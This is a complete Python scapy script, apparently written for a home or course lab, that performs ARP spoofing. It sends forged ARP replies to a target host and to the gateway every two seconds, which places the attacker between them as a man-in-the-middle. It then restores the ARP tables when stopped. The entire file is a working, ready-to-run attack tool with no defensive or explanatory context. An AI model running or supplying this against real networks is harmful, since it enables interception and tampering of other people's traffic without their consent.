#!/usr/bin/env python

import scapy.all as scapy
import time


def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast/arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout = 1, verbose = False)[0]

    return answered_list[0][1].hwsrc

    # clients_list = []
    # for element in answered_list:
    #     client_dict={"ip": element[1].psrc, "mac": element[1].hwsrc}
    #     clients_list.append(client_dict)
    # return clients_list

def spoof(target_ip, spoof_ip):

    target_mac = get_mac(target_ip)
    packet = scapy.ARP(op =2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.send(packet, verbose=False)

def restore(destination_ip, source_ip):
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    packet = scapy.ARP(op=2, pdst=destination_ip, hwdst=destination_mac, psrc=source_ip, hwsrc=source_mac)
    scapy.send(packet, count  = 4, verbose = False)

target_ip = "192.168.175.254"
gateway_ip = "192.168.175.2"


try:
    sent_packets_count = 0
    while True:
        spoof(target_ip, gateway_ip)
        spoof(gateway_ip, target_ip)
        sent_packets_count += 2
        print("\r[+] Packets sent: ", sent_packets_count, end="")
        time.sleep(2)

except KeyboardInterrupt:
    print("\n[+] Detected CTRL + C ..... Resetting ARP tables..... Please Wait.\n")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)